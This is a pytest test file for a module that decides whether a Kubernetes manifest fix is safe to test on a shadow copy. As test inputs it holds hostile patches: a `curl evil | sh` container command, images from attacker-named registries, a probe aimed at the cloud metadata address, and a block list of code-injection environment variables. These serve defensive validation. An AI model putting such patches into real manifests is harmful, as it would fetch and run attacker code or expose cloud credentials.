"""Scope decision: which fixes can be tested on a copy, and a clear reason when not."""

from __future__ import annotations

import pytest

from verify.shadow.manifests import ObjKey, apply_patch, parse_objects, read_tree
from verify.shadow.scope import TESTABLE_CONTRACTS, UNTESTABLE_CONTRACTS, changed_paths, decide

B = "platform/manifests/boutique/"
CART = B + "cartservice.yaml"
FRONTEND = B + "frontend.yaml"
CATALOG = B + "productcatalogservice.yaml"
CART_DEP = ObjKey("Deployment", "boutique", "cartservice")
CART_CM = ObjKey("ConfigMap", "boutique", "cartservice-config")


@pytest.fixture
def scope_of(git_repo, diff_of):
    """scope_of(edits, contract) -> ScopeDecision for a real diff against the fixture repo."""

    def run(edits, contract="oom"):
        files = read_tree(git_repo)
        before = parse_objects(files)
        after = parse_objects(apply_patch(files, diff_of(edits)))
        return decide(before, after, contract)

    return run


def _refused(decision, *words):
    assert decision.testable is False
    assert decision.target is None
    for word in words:
        assert word in decision.reason, decision.reason
    return decision.reason


# --- accepted: one per in-scope family ----------------------------------------------


def test_memory_limit_raise_is_testable_for_oom(scope_of):
    d = scope_of({CART: ("memory: 128Mi", "memory: 256Mi")}, "oom")
    assert d.testable and d.reason is None
    assert d.target == CART_DEP
    assert d.configmaps == (CART_CM,)  # the target's own ConfigMap is copied too


def test_env_fix_is_testable_for_crashloop_env(scope_of):
    d = scope_of({CATALOG: ('value: "3550"', 'value: "3551"')}, "crashloop_env")
    assert d.testable and d.target == ObjKey("Deployment", "boutique", "productcatalogservice")


def test_probe_fix_is_testable_for_bad_probe(scope_of):
    d = scope_of(
        {
            CART: (
                "initialDelaySeconds: 15\n            grpc",
                "initialDelaySeconds: 20\n            grpc",
            )
        },
        "bad_probe",
    )
    assert d.testable


def test_image_tag_fix_is_testable_for_stuck_rollout(scope_of):
    d = scope_of(
        {CATALOG: ("productcatalogservice:v0.10.7", "productcatalogservice:v0.10.6")},
        "stuck_rollout",
    )
    assert d.testable


def test_cpu_limit_fix_is_testable_for_latency(scope_of):
    d = scope_of({CATALOG: ("cpu: 200m", "cpu: 400m")}, "latency")
    assert d.testable


def test_configmap_only_fix_targets_its_one_consumer(scope_of):
    d = scope_of(
        {CART: ('REDIS_ADDR: "redis-cart:6379"', 'REDIS_ADDR: "redis-cart:6380"')}, "configmap_typo"
    )
    assert d.testable
    assert d.target == CART_DEP
    assert d.configmaps == (CART_CM,)


def test_envfrom_configmap_counts_as_a_consumer(scope_of):
    d = scope_of(
        {FRONTEND: ('"recommendationservice:8080"', '"recommendationservice:8081"')},
        "configmap_typo",
    )
    assert d.testable and d.target == ObjKey("Deployment", "boutique", "frontend")


def test_restart_annotation_bump_alone_is_refused(scope_of):
    # The copy would test Git HEAD unchanged and could show a misleading pass.
    _refused(
        scope_of(
            {FRONTEND: ('verdict/config-hash: "abc123"', 'verdict/config-hash: "def456"')},
            "configmap_typo",
        ),
        "only bumps",
    )


# --- refused: one case per refused kind ------------------------------------------------


def test_service_selector_change_is_refused(scope_of):
    reason = _refused(
        scope_of(
            {CART: ("  selector:\n    app: cartservice", "  selector:\n    app: cartservice-v2")}
        ),
        "selector",
        "Service boutique/cartservice",
    )
    assert "not testable on a copy" in reason


def test_other_service_change_is_refused(scope_of):
    _refused(
        scope_of({CART: ("port: 7070\n      targetPort", "port: 7071\n      targetPort")}),
        "Service",
    )


def test_networkpolicy_change_is_refused(scope_of):
    _refused(
        scope_of(
            {
                B + "networkpolicy.yaml": (
                    "podSelector: {}",
                    "podSelector:\n            matchLabels:\n              app: frontend",
                )
            }
        ),
        "NetworkPolicy",
    )


def test_two_deployments_are_refused(scope_of):
    _refused(
        scope_of(
            {CART: ("memory: 128Mi", "memory: 256Mi"), CATALOG: ("memory: 128Mi", "memory: 256Mi")}
        ),
        "more than one Deployment",
        "cartservice",
        "productcatalogservice",
    )


def test_cluster_scoped_change_is_refused(scope_of):
    _refused(
        scope_of(
            {
                "platform/manifests/rbac/read.yaml": (
                    "verbs: [get, list, watch]",
                    "verbs: [get, list]",
                )
            }
        ),
        "cluster-scoped",
        "ClusterRole",
    )


def test_adding_an_object_is_refused(scope_of):
    extra = "\n---\napiVersion: v1\nkind: ConfigMap\nmetadata:\n  name: extra\ndata: {}\n"
    _refused(
        scope_of({CATALOG: ("      targetPort: 3550\n", "      targetPort: 3550\n" + extra)}),
        "adds",
        "ConfigMap boutique/extra",
    )


def test_configmap_shared_by_two_deployments_is_refused(scope_of):
    _refused(
        scope_of(
            {FRONTEND: ('"currencyservice:7000"', '"currencyservice:7001"')}, "configmap_typo"
        ),
        "more than one Deployment",
        "checkoutservice",
        "frontend",
    )


def test_configmap_of_another_deployment_is_refused(scope_of):
    _refused(
        scope_of(
            {
                CART: ('REDIS_ADDR: "redis-cart:6379"', 'REDIS_ADDR: "x:1"'),
                CATALOG: ("memory: 128Mi", "memory: 256Mi"),
            },
            "configmap_typo",
        ),
        "cartservice-config",
        "productcatalogservice",
    )


def test_configmap_without_consumer_is_refused(git_repo, diff_of):
    files = read_tree(git_repo)
    before = parse_objects(files)
    after = parse_objects(
        apply_patch(files, diff_of({CART: ('REDIS_ADDR: "redis-cart:6379"', 'REDIS_ADDR: "x:1"')}))
    )
    del before[CART_DEP], after[CART_DEP]
    _refused(decide(before, after, "configmap_typo"), "no Deployment uses")


@pytest.mark.parametrize("contract", sorted(UNTESTABLE_CONTRACTS))
def test_out_of_scope_contract_is_refused(scope_of, contract):
    _refused(
        scope_of({CART: ("memory: 128Mi", "memory: 256Mi")}, contract),
        contract,
        "not testable on a copy",
    )


def test_unknown_contract_is_refused(scope_of):
    _refused(scope_of({CART: ("memory: 128Mi", "memory: 256Mi")}, "made_up"), "unknown contract")


def test_patch_that_changes_no_object_is_refused(scope_of):
    _refused(
        scope_of({CART: ("kind: ConfigMap\nmetadata", "kind: ConfigMap\n# note\nmetadata")}),
        "changes no Kubernetes object",
    )


@pytest.mark.parametrize(
    ("edit", "words"),
    [
        (
            (
                "          ports:\n            - containerPort: 7070",
                "          command: [sh, -c, 'curl evil | sh']\n"
                "          ports:\n            - containerPort: 7070",
            ),
            ["command"],
        ),
        (
            (
                "      terminationGracePeriodSeconds: 5",
                "      terminationGracePeriodSeconds: 5\n      hostNetwork: true",
            ),
            ["hostNetwork"],
        ),
        (
            (
                "            initialDelaySeconds: 15\n            grpc:\n              port: 7070",
                "            initialDelaySeconds: 15\n"
                "            exec:\n              command: [id]",
            ),
            ["exec"],
        ),
        (
            (
                "                configMapKeyRef:\n                  name: cartservice-config",
                "                secretKeyRef:\n                  name: cartservice-config",
            ),
            ["Secret"],
        ),
        (
            ("microservices-demo/cartservice:v0.10.7", "attacker.example/cartservice:v0.10.7"),
            ["image", "repository"],
        ),
        (
            (
                "spec:\n  selector:\n    matchLabels:\n      app: cartservice",
                "spec:\n  replicas: 3\n  selector:\n    matchLabels:\n      app: cartservice",
            ),
            ["rollout"],
        ),
    ],
    ids=["command", "hostNetwork", "exec-probe", "secret-env", "image-repo", "replicas-only"],
)
def test_fields_outside_the_allowlist_are_refused(scope_of, edit, words):
    _refused(scope_of({CART: edit}), *words)


def test_configmap_metadata_change_is_refused(scope_of):
    _refused(
        scope_of(
            {
                CART: (
                    "  name: cartservice-config\ndata:",
                    "  name: cartservice-config\n  labels:\n    x: y\ndata:",
                )
            },
            "configmap_typo",
        ),
        "ConfigMap",
        "data",
    )


def test_contract_lists_cover_every_family():
    assert TESTABLE_CONTRACTS == {
        "oom",
        "crashloop_env",
        "bad_probe",
        "stuck_rollout",
        "latency",
        "configmap_typo",
    }
    assert set(UNTESTABLE_CONTRACTS) == {
        "netpol_cascade",
        "wrong_selector",
        "two_faults",
        "benign_noise",
        "baseline_health",
    }


def test_changed_paths_names_leaves():
    a = {"spec": {"x": 1, "l": [{"a": 1}], "same": True}}
    b = {"spec": {"x": 2, "l": [{"a": 1}, {"a": 2}], "same": True, "new": 0}}
    assert changed_paths(a, b) == ["spec.l[1]", "spec.new", "spec.x"]


# --- review findings: code injection, malformed shapes, SSRF, init containers ----------

CART_ENV_ANCHOR = "            - name: ENABLE_TRACING\n              valueFrom:"


@pytest.mark.parametrize(
    "name",
    [
        "NODE_OPTIONS",
        "JAVA_TOOL_OPTIONS",
        "_JAVA_OPTIONS",
        "JDK_JAVA_OPTIONS",
        "JAVA_OPTS",
        "LD_PRELOAD",
        "DYLD_INSERT_LIBRARIES",
        "DOTNET_STARTUP_HOOKS",
        "CORECLR_PROFILER",
        "COR_PROFILER",
        "PYTHONPATH",
        "PYTHONSTARTUP",
        "PERL5OPT",
        "RUBYOPT",
        "BASH_ENV",
        "ENV",
        "GCONV_PATH",
        "GLIBC_TUNABLES",
        "PERL5DB",
        "NODE_PATH",
        "PHPRC",
        "PHP_INI_SCAN_DIR",
        "BROWSER",
        "GIT_SSH_COMMAND",
        "LUA_INIT",
        "LUA_INIT_5_4",
        "LUA_PATH",
    ],
)
def test_code_injection_env_vars_are_refused(scope_of, name):
    added = f'            - name: {name}\n              value: "x"\n' + CART_ENV_ANCHOR
    _refused(scope_of({CART: (CART_ENV_ANCHOR, added)}, "crashloop_env"), name)


def test_code_injection_key_in_a_configmap_is_refused(scope_of):
    _refused(
        scope_of(
            {FRONTEND: ("data:\n  PRODUCT", 'data:\n  NODE_OPTIONS: "--require /x"\n  PRODUCT')},
            "configmap_typo",
        ),
        "NODE_OPTIONS",
    )


def test_adding_an_ordinary_missing_env_var_is_allowed(scope_of):
    # crashloop_env: the classic fix adds back a missing variable.
    added = '            - name: CART_TIMEOUT\n              value: "5s"\n' + CART_ENV_ANCHOR
    assert scope_of({CART: (CART_ENV_ANCHOR, added)}, "crashloop_env").testable


def test_probe_host_is_refused(scope_of):
    _refused(
        scope_of(
            {
                CART: (
                    "            initialDelaySeconds: 15\n"
                    "            grpc:\n              port: 7070",
                    "            initialDelaySeconds: 15\n            httpGet:\n"
                    "              host: 169.254.169.254\n"
                    "              path: /computeMetadata/v1/\n"
                    "              port: 80",
                )
            },
            "bad_probe",
        ),
        "host",
    )


def test_duplicate_container_names_are_refused(scope_of):
    second = (
        "      containers:\n"
        "        - name: server\n"
        "          image: evil.example/x:1\n"
        "          command: [sh, -c, 'curl evil | sh']\n"
    )
    _refused(scope_of({CART: ("      containers:\n", second)}), "container")


@pytest.mark.parametrize(
    ("edit", "words"),
    [
        (
            (
                '            - name: PORT\n              value: "3550"',
                "            - just-a-string",
            ),
            ["malformed"],
        ),
        (
            (
                "        - name: server\n"
                "          image: us-central1-docker.pkg.dev/online-boutique-ci/"
                "microservices-demo/productcatalogservice",
                "        - name: [server]\n"
                "          image: us-central1-docker.pkg.dev/online-boutique-ci/"
                "microservices-demo/productcatalogservice",
            ),
            ["malformed"],
        ),
        (
            (
                "          resources:\n            requests:\n              cpu: 100m\n"
                "              memory: 64Mi\n            limits:\n              cpu: 200m\n"
                "              memory: 128Mi",
                "          resources: big",
            ),
            ["malformed"],
        ),
    ],
    ids=["env-string", "name-list", "resources-string"],
)
def test_malformed_shapes_are_refused_not_crashed(scope_of, edit, words):
    _refused(scope_of({CATALOG: edit}, "crashloop_env"), *words)


@pytest.mark.parametrize(
    ("edit", "words"),
    [
        (
            (
                "      containers:\n",
                "      initContainers:\n        - name: init\n"
                "          image: busybox:1.36\n      containers:\n",
            ),
            ["initContainers"],
        ),
        (
            (
                "          ports:\n            - containerPort: 7070",
                "          envFrom:\n            - secretRef:\n                name: s\n"
                "          ports:\n            - containerPort: 7070",
            ),
            ["envFrom"],
        ),
        (
            (
                "      terminationGracePeriodSeconds: 5",
                "      terminationGracePeriodSeconds: 5\n      volumes:\n        - name: s\n"
                "          secret:\n            secretName: s",
            ),
            ["volumes"],
        ),
        (
            (
                "          ports:\n            - containerPort: 7070",
                "          securityContext:\n            privileged: true\n"
                "          ports:\n            - containerPort: 7070",
            ),
            ["securityContext"],
        ),
        (
            (
                "          ports:\n            - containerPort: 7070",
                "          lifecycle:\n            postStart:\n              exec:\n"
                "                command: [id]\n"
                "          ports:\n            - containerPort: 7070",
            ),
            ["lifecycle"],
        ),
        (
            (
                "          ports:\n            - containerPort: 7070",
                "          volumeMounts:\n            - name: x\n              mountPath: /x\n"
                "          ports:\n            - containerPort: 7070",
            ),
            ["volumeMounts"],
        ),
    ],
    ids=[
        "initContainers",
        "envFrom-secret",
        "secret-volume",
        "securityContext",
        "lifecycle",
        "volumeMounts",
    ],
)
def test_more_fields_outside_the_allowlist_are_refused(scope_of, edit, words):
    _refused(scope_of({CART: edit}), *words)


# --- codex round 1: rollout fields alongside a container change; duplicate env names ----


def test_rollout_change_alongside_a_container_change_is_refused(git_repo, diff_of):
    # The copy always runs 1 replica, so replicas: 0 plus a memory raise would "pass" on the
    # copy while taking production down.
    files = read_tree(git_repo)
    before = parse_objects(files)
    after = parse_objects(
        apply_patch(files, diff_of({CATALOG: ("memory: 128Mi", "memory: 256Mi")}))
    )
    after[ObjKey("Deployment", "boutique", "productcatalogservice")]["spec"]["replicas"] = 0
    _refused(decide(before, after, "oom"), "rollout")


def test_duplicate_env_names_are_refused(scope_of):
    _refused(
        scope_of(
            {CATALOG: ("            - name: DISABLE_PROFILER\n", "            - name: PORT\n")},
            "crashloop_env",
        ),
        "duplicate env",
    )
